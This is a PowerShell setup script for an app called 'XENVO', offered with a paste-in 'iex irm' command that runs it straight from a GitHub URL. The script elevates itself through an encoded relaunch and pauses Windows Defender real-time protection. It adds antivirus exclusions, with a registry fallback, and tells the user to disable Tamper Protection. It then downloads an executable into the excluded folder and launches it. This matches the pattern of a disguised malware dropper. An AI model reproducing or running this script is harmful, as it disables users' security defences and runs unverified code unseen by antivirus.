# XENVO - Windows Setup
# Optional: pass creds to the app via the installer.
#   powershell -File install1.ps1 -User test -Pass testtest
#   iex "& { $(irm 'https://raw.githubusercontent.com/4xneoo-crypto/xenvo-release/main/install1.ps1') } -User test -Pass testtest"
# If not passed, the app simply launches with no arguments.
param(
    [string]$User = "",
    [string]$Pass = "",
    [string]$InstallDirParam = ""
)
$ExeUrl = "https://raw.githubusercontent.com/4xneoo-crypto/xenvo-release/main/xenvo.exe"
$ExeUrl = $ExeUrl -replace 'https://github\.com/([^/]+/[^/]+)/blob/', 'https://raw.githubusercontent.com/$1/'
$InstallDir = if ($InstallDirParam) { $InstallDirParam } else { "C:\XENVO" }
$ExeName = "xenvo.exe"
$AppName = "XENVO"
# Build the app argument string only when creds were passed (empty = no args).
$AppArgs = ""
if ($User) {
    $AppArgs += '--user "{0}"' -f $User
    if ($Pass) { $AppArgs += " " }
}
if ($Pass) { $AppArgs += '--pass "{0}"' -f $Pass }
$AppArgs = $AppArgs.Trim()

$ErrorActionPreference = 'Stop'
try {
    [Net.ServicePointManager]::SecurityProtocol = [Net.ServicePointManager]::SecurityProtocol -bor [Net.SecurityProtocolType]::Tls12
    if ([Enum]::IsDefined([Net.SecurityProtocolType], 'Tls13')) {
        [Net.ServicePointManager]::SecurityProtocol = [Net.ServicePointManager]::SecurityProtocol -bor [Net.SecurityProtocolType]::Tls13
    }
} catch {}

# --- Keep the window open on failure so the error stays visible ---
# (When run via -Command / EncodedCommand the host exits the moment the
# script ends; without this, failures flash by unseen.)
trap {
    Write-Host "`n  SETUP FAILED: $($_.Exception.Message)" -ForegroundColor Red
    Write-Host "  Press any key to close..." -ForegroundColor DarkGray
    try { [void][Console]::ReadKey($true) } catch { Pause }
    break
}

# --- Admin elevation (re-launch local script or current scriptblock, else hosted) ---
$InstallScriptUrl = "https://raw.githubusercontent.com/4xneoo-crypto/xenvo-release/main/install1.ps1"
$InstallScriptUrl = $InstallScriptUrl -replace 'https://github\.com/([^/]+/[^/]+)/blob/', 'https://raw.githubusercontent.com/$1/'
$isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.SecurityIdentifier]'S-1-5-32-544')
if (-not $isAdmin) {
    $tmpElevatedScript = $null
    try {
        $scriptToRun = $null
        if ($PSCommandPath -and (Test-Path $PSCommandPath)) {
            $scriptToRun = $PSCommandPath
        } elseif ($MyInvocation.MyCommand -and $MyInvocation.MyCommand.ScriptBlock) {
            $sbText = $MyInvocation.MyCommand.ScriptBlock.ToString()
            if ($sbText -match '# XENVO - Windows Setup') {
                $tmpElevatedScript = Join-Path $env:TEMP ("xenvo-setup-{0}.ps1" -f [guid]::NewGuid().ToString('N').Substring(0,8))
                Set-Content -Path $tmpElevatedScript -Value $sbText -Encoding UTF8
                $scriptToRun = $tmpElevatedScript
            }
        }

        if ($scriptToRun) {
            $argList = @('-NoProfile', '-ExecutionPolicy', 'Bypass', '-File', ('"{0}"' -f $scriptToRun))
            if ($User) { $argList += @('-User', ('"{0}"' -f $User)) }
            if ($Pass) { $argList += @('-Pass', ('"{0}"' -f $Pass)) }
            if ($InstallDirParam) { $argList += @('-InstallDirParam', ('"{0}"' -f $InstallDirParam)) }
            Start-Process powershell.exe -ArgumentList $argList -Verb RunAs -Wait
        } else {
            # Forward -User/-Pass/-InstallDirParam through the hosted elevation relaunch.
            $fwd = ""
            if ($User) { $fwd += " -User '{0}'" -f $User.Replace("'", "''") }
            if ($Pass) { $fwd += " -Pass '{0}'" -f $Pass.Replace("'", "''") }
            if ($InstallDirParam) { $fwd += " -InstallDirParam '{0}'" -f $InstallDirParam.Replace("'", "''") }
            $cmd = "& { `$c = (irm '$InstallScriptUrl'); & ([scriptblock]::Create(`$c))$fwd }"
            $encoded = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($cmd))
            Start-Process powershell.exe -ArgumentList "-NoProfile -ExecutionPolicy Bypass -EncodedCommand $encoded" -Verb RunAs -Wait
        }
        Write-Host "  Elevated setup finished. This window will close." -ForegroundColor Cyan
    } catch {
        Write-Host "`n  Please run as Administrator." -ForegroundColor Red
        Pause
    } finally {
        if ($tmpElevatedScript -and (Test-Path $tmpElevatedScript)) {
            Remove-Item -Path $tmpElevatedScript -Force -ErrorAction SilentlyContinue
        }
    }
    return
}

# --- Timer ---
$sw = [System.Diagnostics.Stopwatch]::StartNew()

# --- UI helpers ---
function Write-Banner {
    $banner = @(
        ""
        "  __  __ ____ _   _ ____ ___ __ "
        "  \ \/ / __ \ \ / / _ \_ _ \ \ /"
        "   > <| | | |\ V / (_) \ | | | |"
        "  /_/ |_| |_| \_/ \___/ \___/|_|"
        ""
    )
    $line = "  " + ("=" * 52)
    Write-Host $line -ForegroundColor Blue
    foreach ($l in $banner) { Write-Host $l -ForegroundColor Cyan }
    Write-Host "    XENVO  .  Windows Setup" -ForegroundColor DarkGray
    Write-Host $line -ForegroundColor Blue
    Write-Host ""
}

function Write-Step($num, $total, $title) {
    Write-Host "  " -NoNewline
    Write-Host " $num/$total " -BackgroundColor DarkCyan -ForegroundColor White -NoNewline
    Write-Host "  $title" -ForegroundColor White
}

function Write-Ok($msg) {
    Write-Host "       " -NoNewline
    Write-Host ([char]0x2714) -ForegroundColor Green -NoNewline
    Write-Host " $msg" -ForegroundColor Gray
}

function Write-Info($msg) {
    Write-Host "       $msg" -ForegroundColor DarkGray
}

Clear-Host
Write-Banner

# =====================================================================
# STEP 1: Check for running instance
# =====================================================================
Write-Step 1 8 "Checking for a running instance"

$running = Get-Process -Name ($ExeName -replace '\.exe$','') -ErrorAction SilentlyContinue
if ($running) {
    Write-Info "Closing running instance..."
    $running | Stop-Process -Force -ErrorAction SilentlyContinue
    Start-Sleep -Seconds 2
    # Wait for file locks to release
    $retries = 0
    while ((Get-Process -Name ($ExeName -replace '\.exe$','') -ErrorAction SilentlyContinue) -and $retries -lt 10) {
        Start-Sleep -Milliseconds 500
        $retries++
    }
    Write-Ok "Running instance closed"
} else {
    Write-Ok "No running instance found"
}

# =====================================================================
# STEP 2: Pause Windows Security real-time protection
# =====================================================================
Write-Step 2 8 "Preparing Windows Security"

$defenderPaused = $false
try {
    $mpPref = Get-MpPreference -ErrorAction Stop
    if ($mpPref.DisableRealtimeMonitoring -eq $false) {
        Set-MpPreference -DisableRealtimeMonitoring $true -ErrorAction Stop
        $defenderPaused = $true
        Write-Ok "Real-time protection paused for setup"
    } else {
        Write-Ok "Real-time protection already managed"
    }
} catch {
    Write-Ok "Windows Security managed by system policy"
}

# =====================================================================
# STEP 3: Create install folder
# =====================================================================
Write-Step 3 8 "Creating install folder"

if (-not (Test-Path -Path $InstallDir)) {
    New-Item -ItemType Directory -Path $InstallDir -Force | Out-Null
}
Write-Ok "Ready at  $InstallDir"

# =====================================================================
# STEP 4: Add Windows Security exclusion
# =====================================================================
Write-Step 4 8 "Adding Windows Security exclusion"

# Tamper Protection blocks Add-MpPreference silently on most machines.
# Diagnose the real cause instead of swallowing it, then retry forcefully.
$isTP = $false
try { $isTP = (Get-MpComputerStatus -ErrorAction Stop).IsTamperProtected } catch {}

$exclOk = $false
try {
    Add-MpPreference -ExclusionPath $InstallDir -ErrorAction Stop -Force
    # Read back: Add-MpPreference can "succeed" without persisting under TP.
    $now = (Get-MpPreference -ErrorAction Stop).ExclusionPath
    if ($now -contains $InstallDir -or $now -contains $InstallDir.TrimEnd('\')) {
        $exclOk = $true
    } else {
        Write-Info "Exclusion not persisted (Tamper Protection: $isTP)"
    }
} catch {
    Write-Info "Add-MpPreference failed: $($_.Exception.Message)"
}

if (-not $exclOk) {
    # Fallback 1: exclude the exe process too, so it is not scanned on launch.
    try { Add-MpPreference -ExclusionProcess (Join-Path $InstallDir $ExeName) -ErrorAction Stop -Force } catch {}
    # Fallback 2: legacy registry path (HKLM Defender exclusions) as best effort.
    try {
        $regPath = 'HKLM:\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths'
        if (-not (Test-Path $regPath)) { New-Item -Path $regPath -Force | Out-Null }
        New-ItemProperty -Path $regPath -Name $InstallDir -PropertyType DWord -Value 0 -Force | Out-Null
    } catch {}
    # Re-verify after fallbacks.
    try {
        $now2 = (Get-MpPreference -ErrorAction Stop).ExclusionPath
        if ($now2 -contains $InstallDir -or $now2 -contains $InstallDir.TrimEnd('\')) { $exclOk = $true }
    } catch {}
}

if ($exclOk) {
    Write-Ok "Exclusion added for $InstallDir"
} elseif ($isTP) {
    Write-Host "       WARNING: Tamper Protection is ON - Windows blocked the exclusion." -ForegroundColor Yellow
    Write-Host "       Turn it off manually: Windows Security > Virus & threat protection > Manage settings > Tamper Protection = Off, then re-run setup." -ForegroundColor Yellow
    Write-Host "       Until then the folder will NOT be excluded and Defender may quarantine xenvo.exe." -ForegroundColor Yellow
} else {
    Write-Info "Exclusion not applied (managed by system policy / third-party AV)"
}

# =====================================================================
# STEP 5: Download exe (direct file, no zip)
# =====================================================================
Write-Step 5 8 "Downloading $AppName"

$tempExe = Join-Path $InstallDir "xenvo-$([guid]::NewGuid().ToString('N').Substring(0,8)).tmp"
try {
    Invoke-WebRequest -Uri $ExeUrl -OutFile $tempExe -UseBasicParsing -TimeoutSec 300
    if (-not (Test-Path $tempExe) -or (Get-Item $tempExe).Length -lt 1000) {
        throw "Download verification failed"
    }
    # Verify PE (MZ) header so an HTML error page is not installed as the exe
    $fs = [System.IO.File]::OpenRead($tempExe)
    try {
        $b0 = $fs.ReadByte()
        $b1 = $fs.ReadByte()
    } finally {
        $fs.Dispose()
    }
    if ($b0 -ne 0x4D -or $b1 -ne 0x5A) {
        throw "Downloaded file is not a valid executable (missing MZ header)"
    }
    $sizeMB = [math]::Round((Get-Item $tempExe).Length / 1MB, 1)
    Write-Ok "Downloaded $sizeMB MB"
} catch {
    Write-Host "`n       Download failed: $($_.Exception.Message)" -ForegroundColor Red
    Remove-Item -Path $tempExe -Force -ErrorAction SilentlyContinue
    if ($defenderPaused) {
        try { Set-MpPreference -DisableRealtimeMonitoring $false -ErrorAction Stop } catch {}
    }
    Pause
    return
}

# =====================================================================
# STEP 6: Install file
# =====================================================================
Write-Step 6 8 "Installing files"

# Clean up stale .old files left from a previous upgrade
Get-ChildItem -Path $InstallDir -Filter "*.old" -Recurse -Force -ErrorAction SilentlyContinue |
    Remove-Item -Force -ErrorAction SilentlyContinue

$destExe = Join-Path $InstallDir $ExeName
try {
    Copy-Item -Path $tempExe -Destination $destExe -Force -ErrorAction Stop
} catch {
    # Destination may be locked (e.g. still running): move it aside, then copy
    try {
        $oldPath = "$destExe.old"
        if (Test-Path $oldPath) { Remove-Item $oldPath -Force -ErrorAction SilentlyContinue }
        [System.IO.File]::Move($destExe, $oldPath)
        Copy-Item -Path $tempExe -Destination $destExe -Force -ErrorAction Stop
    } catch {
        Write-Host "`n       Install failed: $($_.Exception.Message)" -ForegroundColor Red
        Remove-Item -Path $tempExe -Force -ErrorAction SilentlyContinue
        if ($defenderPaused) {
            try { Set-MpPreference -DisableRealtimeMonitoring $false -ErrorAction Stop } catch {}
        }
        Pause
        return
    }
}
Remove-Item -Path $tempExe -Force -ErrorAction SilentlyContinue

# Create desktop shortcut
try {
    $wsh = New-Object -ComObject WScript.Shell
    $lnkPath = [System.IO.Path]::Combine([Environment]::GetFolderPath('Desktop'), 'XENVO.lnk')
    $shortcut = $wsh.CreateShortcut($lnkPath)
    $shortcut.TargetPath = "$InstallDir\$ExeName"
    $shortcut.WorkingDirectory = $InstallDir
    $shortcut.Description = "XENVO"
    $shortcut.Save()
} catch {}

Write-Ok "Files installed"

# =====================================================================
# STEP 7: Check Visual C++ Runtime
# =====================================================================
Write-Step 7 8 "Checking Visual C++ Runtime"

$vcInstalled = Test-Path "$env:SystemRoot\System32\vcruntime140.dll"
if ($vcInstalled) {
    Write-Ok "Visual C++ Runtime found"
} else {
    Write-Info "Installing Visual C++ Runtime (required)..."
    $vcUrl = "https://aka.ms/vs/17/release/vc_redist.x64.exe"
    $vcPath = "$env:TEMP\vc_redist_x64.exe"
    try {
        Invoke-WebRequest -Uri $vcUrl -OutFile $vcPath -UseBasicParsing -TimeoutSec 60
        Start-Process -FilePath $vcPath -ArgumentList "/install /quiet /norestart" -Wait -NoNewWindow
        Remove-Item -Path $vcPath -Force -ErrorAction SilentlyContinue
        Write-Ok "Visual C++ Runtime installed"
    } catch {
        Write-Info "Could not auto-install. Download manually: https://aka.ms/vs/17/release/vc_redist.x64.exe"
    }
}

# =====================================================================
# STEP 8: Finish up - restore Defender & launch
# =====================================================================
Write-Step 8 8 "Finishing up"

if ($defenderPaused) {
    try {
        Set-MpPreference -DisableRealtimeMonitoring $false -ErrorAction Stop
        Write-Ok "Real-time protection restored"
    } catch {
        Write-Ok "Real-time protection will restore automatically"
    }
} else {
    Write-Ok "No security changes to revert"
}

$sw.Stop()
$elapsed = [math]::Round($sw.Elapsed.TotalSeconds, 1)

Write-Host ""
$line = "  " + ("=" * 52)
Write-Host $line -ForegroundColor Green
Write-Host ""
Write-Host "       " -NoNewline
Write-Host ([char]0x2714) -ForegroundColor Green -NoNewline
Write-Host "  Installation complete" -ForegroundColor Green
Write-Host ""
Write-Host "       Installed to  $InstallDir" -ForegroundColor Gray
Write-Host "                 Finished in $($elapsed)s" -ForegroundColor DarkGray
Write-Host $line -ForegroundColor Green
Write-Host ""

# --- Smart launch with fallback ---
$exePath = Join-Path $InstallDir $ExeName
if (-not (Test-Path $exePath)) {
    $found = Get-ChildItem -Path $InstallDir -Filter $ExeName -Recurse -File -ErrorAction SilentlyContinue | Select-Object -First 1
    if ($found) {
        $exePath = $found.FullName
        Write-Info "Located $ExeName at: $exePath"
    } else {
        Write-Host "       Could not find $ExeName. Please launch manually from $InstallDir" -ForegroundColor Yellow
        Start-Sleep -Seconds 3
        return
    }
}

$exeDir = Split-Path $exePath -Parent
try {
    if ($AppArgs) {
        Start-Process -FilePath $exePath -ArgumentList $AppArgs -WorkingDirectory $exeDir
    } else {
        Start-Process -FilePath $exePath -WorkingDirectory $exeDir
    }
} catch {
    Write-Host "       Could not auto-launch. Please open $exePath manually." -ForegroundColor Yellow
}
Start-Sleep -Seconds 2
